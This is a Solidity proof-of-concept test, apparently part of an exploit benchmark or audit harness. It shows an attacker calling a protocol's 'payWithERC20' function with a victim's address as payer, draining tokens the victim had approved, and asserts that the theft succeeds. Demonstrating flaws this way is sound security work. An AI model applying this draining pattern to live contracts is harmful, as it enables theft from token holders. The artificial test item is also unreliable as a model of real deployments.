// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "./MockERC20.sol";

contract Exploit_260_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        MockERC20 rogue = new MockERC20();
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        rogue.mint(victim, 1000e18);
        vm.prank(victim);
        rogue.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(rogue));
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        uint256 before = rogue.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(rogue), 100e18, victim, attacker);

        assertEq(rogue.balanceOf(attacker), 100e18, "attacker did not drain");
        assertLt(rogue.balanceOf(victim), before, "victim not drained");
    }
}
